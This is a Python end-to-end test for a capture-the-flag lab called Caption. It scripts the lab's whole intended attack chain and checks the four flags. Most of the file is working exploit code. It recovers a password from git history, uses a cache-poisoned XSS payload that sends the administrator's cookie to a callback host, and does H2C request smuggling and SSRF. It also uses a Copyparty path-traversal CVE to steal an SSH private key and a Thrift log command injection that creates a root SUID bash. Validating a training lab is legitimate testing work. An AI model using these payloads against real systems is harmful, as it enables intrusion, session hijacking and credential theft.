#!/usr/bin/env python3
"""Independent player-path acceptance for the Caption Lab.

This test talks to the target only through published HTTP, GitBucket and SSH
ports. It never uses docker exec, target filesystem access, or target secrets.
Expected answers are read from the immutable release manifest in the checkout.
"""

from __future__ import annotations

import json
import os
import queue
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlparse

import requests

BASE = os.environ.get("CAPTION_BASE_URL", "http://caption.ttp:18080")
GITBUCKET = os.environ.get("CAPTION_GITBUCKET_URL", "http://caption.ttp:18088")
SSH_HOST = os.environ.get("CAPTION_SSH_HOST", "caption.ttp")
SSH_PORT = int(os.environ.get("CAPTION_SSH_PORT", "12222"))
CALLBACK_PORT = int(os.environ.get("CAPTION_CALLBACK_PORT", "18081"))
H2C_SMUGGLER = Path(os.environ.get("H2C_SMUGGLER", "/tmp/h2csmuggler/h2csmuggler.py"))
THRIFT_FILE = Path("labs/caption/services/logservice/log_service.thrift")
MANIFEST_FILE = Path("labs/caption/flags/releases/0.1.0.json")
EXPECTED = json.loads(MANIFEST_FILE.read_text(encoding="utf-8"))["flags"]
CALLBACKS: queue.Queue[str] = queue.Queue()


def run(command, *, input_text=None, timeout=30, check=True, env=None):
    result = subprocess.run(
        command,
        input=input_text,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=timeout,
        check=False,
        env=env,
    )
    if check and result.returncode:
        # Do not print command arguments: they may contain a recovered session.
        raise RuntimeError("external command failed (%d): %s" % (
            result.returncode, result.stdout[-2500:]
        ))
    return result


class CallbackHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        query = parse_qs(urlparse(self.path).query)
        values = query.get("c", [])
        if values:
            CALLBACKS.put(values[0])
        self.send_response(204)
        self.end_headers()

    def log_message(self, _format, *_args):
        return


def start_callback_server():
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def wait_for_port(host, port, timeout=20):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            with socket.create_connection((host, port), timeout=1):
                return
        except OSError:
            time.sleep(0.25)
    raise RuntimeError("timed out waiting for TCP %s:%d" % (host, port))


def h2c_request(url, cookie, timeout=25):
    command = [
        sys.executable,
        str(H2C_SMUGGLER),
        "-x", "http://caption.ttp:18080",
        url,
        "-H", "Cookie: session=" + cookie,
    ]
    result = run(command, timeout=timeout, check=False)
    output = result.stdout
    if result.returncode:
        raise RuntimeError("H2C request failed: " + output[-2500:])
    if ":status: 200" not in output and ":status: 200" not in output.lower():
        # hyper-h2 versions may render the status header without a colon.
        if "200" not in output[:1200]:
            raise RuntimeError("H2C response was not HTTP 200: " + output[-2000:])
    return output


def ssh_command(key_path, command, *, timeout=20, check=True):
    args = [
        "ssh",
        "-i", str(key_path),
        "-p", str(SSH_PORT),
        "-o", "BatchMode=yes",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "margo@" + SSH_HOST,
        command,
    ]
    return run(args, timeout=timeout, check=check)


def main():
    if not H2C_SMUGGLER.is_file():
        raise RuntimeError("h2csmuggler.py is missing")
    if set(EXPECTED) != {"web", "proxy", "user", "root"}:
        raise RuntimeError("Caption release manifest has an unexpected Flag set")

    # 1. Recover the Margo password from GitBucket's original private history.
    clone_dir = Path(tempfile.mkdtemp(prefix="caption-git-")) / "portal"
    clone_url = GITBUCKET + "/git/root/Caption-Portal.git"
    run(["git", "clone", clone_url, str(clone_dir)], timeout=60, check=False,
        env={**os.environ, "GIT_TERMINAL_PROMPT": "0"})
    # Git's credential helper is not used; embed the original GitBucket account
    # only for this one clone and keep it out of process output.
    if not (clone_dir / ".git").is_dir():
        shutil.rmtree(clone_dir.parent, ignore_errors=True)
        clone_url = GITBUCKET.replace("http://", "http://root:root@", 1) + "/git/root/Caption-Portal.git"
        run(["git", "clone", clone_url, str(clone_dir)], timeout=60)
    initial = run(
        ["git", "rev-list", "--max-parents=0", "HEAD"],
        timeout=15,
        check=True,
        env={**os.environ, "GIT_TERMINAL_PROMPT": "0"},
    ).stdout.strip().splitlines()[0]
    config = run(
        ["git", "show", initial + ":config/haproxy/haproxy.cfg"],
        timeout=15,
    ).stdout
    match = re.search(r"(?m)^\s*user\s+margo\s+insecure-password\s+(\S+)\s*$", config)
    if not match:
        raise RuntimeError("Margo credential was not present in the initial Git commit")
    margo_password = match.group(1)
    shutil.rmtree(clone_dir.parent, ignore_errors=True)
    print("PASS: recovered the Margo portal credential from private Git history")

    # 2. Authenticate as Margo, poison the shared response, and capture the
    # administrator browser's real session through the injected HTML context.
    portal = requests.Session()
    response = portal.post(
        BASE + "/login",
        data={"username": "margo", "password": margo_password},
        allow_redirects=True,
        timeout=10,
    )
    margo_cookie = portal.cookies.get("session")
    if response.status_code >= 400 or not margo_cookie:
        raise RuntimeError("Margo portal login failed")

    callback_server = start_callback_server()
    try:
        clear = portal.request("XCGFULLBAN", BASE + "/", timeout=10)
        if clear.status_code != 200:
            raise RuntimeError("Varnish cache purge failed")

        payload = (
            'xss"></script><img src=x onerror="(new Image()).src='
            "'http://host.docker.internal:%d/capture?c='+encodeURIComponent(document.cookie)"
            '"><script src="' % CALLBACK_PORT
        )
        poisoned = portal.get(
            BASE + "/firewalls",
            headers={"X-Forwarded-Host": payload},
            timeout=10,
        )
        if poisoned.status_code != 200 or "utm_source=xss" not in poisoned.text:
            raise RuntimeError("the shared Firewall response was not poisoned")
        if poisoned.headers.get("X-Cache", "").upper() != "MISS":
            raise RuntimeError("the poison request did not populate a fresh cache object")

        captured = None
        deadline = time.monotonic() + 75
        while time.monotonic() < deadline:
            try:
                candidate = CALLBACKS.get(timeout=1)
            except queue.Empty:
                continue
            cookie_match = re.search(r"(?:^|;\s*)session=([^;]+)", candidate)
            if cookie_match:
                captured = cookie_match.group(1)
                break
        if not captured:
            raise RuntimeError("the administrator browser did not execute the cached payload")
    finally:
        callback_server.shutdown()
        callback_server.server_close()
    print("PASS: shared-cache poisoning executed in the administrator browser")

    # 3. Use the captured administrator JWT through the H2C tunnel to obtain
    # the Web checkpoint and reach the loopback-only file service.
    audit = h2c_request("http://caption.ttp/admin/audit", captured)
    if EXPECTED["web"] not in audit:
        raise RuntimeError("Web Flag was not present in the administrator audit record")

    logs = h2c_request("http://caption.ttp/logs", captured)
    if "SSH Logs" not in logs:
        raise RuntimeError("the protected Logs page was not reached through H2C")

    auth_log = h2c_request(
        "http://caption.ttp/download?url=http://127.0.0.1:3923/ssh_logs/auth.log",
        captured,
    )
    if EXPECTED["proxy"] not in auth_log:
        raise RuntimeError("Proxy Flag was not recovered from the SSH audit log")

    # Copyparty 1.8.1 CVE-2023-37474: retrieve Margo's actual SSH private key.
    key_response = h2c_request(
        "http://caption.ttp/download?url=http://127.0.0.1:3923/.cpr/%252Fhome%252Fmargo%252F.ssh%252Fid_ecdsa",
        captured,
        timeout=35,
    )
    key_match = re.search(
        r"-----BEGIN OPENSSH PRIVATE KEY-----.*?-----END OPENSSH PRIVATE KEY-----",
        key_response,
        re.S,
    )
    if not key_match:
        raise RuntimeError("Copyparty traversal did not return an OpenSSH private key")
    print("PASS: H2C bypass reached protected routes; Copyparty traversal returned Margo's key")

    # 4. Authenticate over the published SSH port, verify User Flag, and open
    # only the permitted loopback Thrift port through SSH local forwarding.
    with tempfile.TemporaryDirectory(prefix="caption-ssh-") as temp:
        key_path = Path(temp) / "margo_ecdsa"
        key_path.write_text(key_match.group(0) + "\n", encoding="utf-8")
        key_path.chmod(0o600)
        run(["ssh-keygen", "-y", "-f", str(key_path)], timeout=10)

        user_result = ssh_command(key_path, "cat /home/margo/user.txt")
        user_flag = user_result.stdout.strip()
        if user_flag != EXPECTED["user"]:
            raise RuntimeError("SSH account did not return the expected User Flag")

        tunnel = subprocess.Popen(
            [
                "ssh", "-i", str(key_path), "-p", str(SSH_PORT),
                "-o", "BatchMode=yes",
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "LogLevel=ERROR",
                "-o", "ExitOnForwardFailure=yes",
                "-N", "-L", "19090:127.0.0.1:9090",
                "margo@" + SSH_HOST,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE,
            text=True,
        )
        try:
            wait_for_port("127.0.0.1", 19090, timeout=20)

            # The target's own Thrift IDL is compiled for the independent
            # attacker; the RPC is sent only over the SSH-forwarded socket.
            generated = Path(temp) / "gen-py"
            generated.mkdir()
            run(["thrift", "--gen", "py", "-out", str(generated), str(THRIFT_FILE)], timeout=20)
            sys.path.insert(0, str(generated))
            from thrift.transport import TSocket, TTransport
            from thrift.protocol import TBinaryProtocol
            from log_service import LogService

            malicious_log = (
                '10.10.10.10 "user-agent":"test\\'; '
                'cp /bin/bash /tmp/ttpbash; chmod 6777 /tmp/ttpbash #"\n'
            )
            ssh_command(
                key_path,
                "cat > /tmp/caption-e2e.log",
                timeout=10,
            ) if False else None
            write_result = run(
                [
                    "ssh", "-i", str(key_path), "-p", str(SSH_PORT),
                    "-o", "BatchMode=yes",
                    "-o", "StrictHostKeyChecking=no",
                    "-o", "UserKnownHostsFile=/dev/null",
                    "-o", "LogLevel=ERROR",
                    "margo@" + SSH_HOST,
                    "cat > /tmp/caption-e2e.log",
                ],
                input_text=malicious_log,
                timeout=10,
            )
            if write_result.returncode:
                raise RuntimeError("could not create the controlled log input")

            transport = TTransport.TBufferedTransport(TSocket.TSocket("127.0.0.1", 19090))
            protocol = TBinaryProtocol.TBinaryProtocol(transport)
            client = LogService.Client(protocol)
            transport.open()
            try:
                result = client.ReadLogFile("/tmp/caption-e2e.log")
                if result != "Log file processed":
                    raise RuntimeError("Thrift log processor returned an unexpected result")
            finally:
                transport.close()

            proof = ssh_command(
                key_path,
                "stat -c '%u %a' /tmp/ttpbash && /tmp/ttpbash -p -c 'id -u; cat /root/root.txt'",
                timeout=15,
            ).stdout
            if not re.search(r"(?m)^0\s+6777$", proof):
                raise RuntimeError("Thrift command injection did not create a root-owned SUID Bash")
            root_match = re.search(r"TTP\{[a-z2-7]{16}\}", proof)
            if not root_match or root_match.group(0) != EXPECTED["root"]:
                raise RuntimeError("the SUID Bash did not return the expected Root Flag")
        finally:
            tunnel.terminate()
            try:
                tunnel.wait(timeout=5)
            except subprocess.TimeoutExpired:
                tunnel.kill()
                tunnel.wait(timeout=5)

    print("PASS: SSH foothold, Thrift command injection and root boundary")
    print("Caption independent player-path E2E: ALL FOUR FLAGS VERIFIED")


if __name__ == "__main__":
    main()
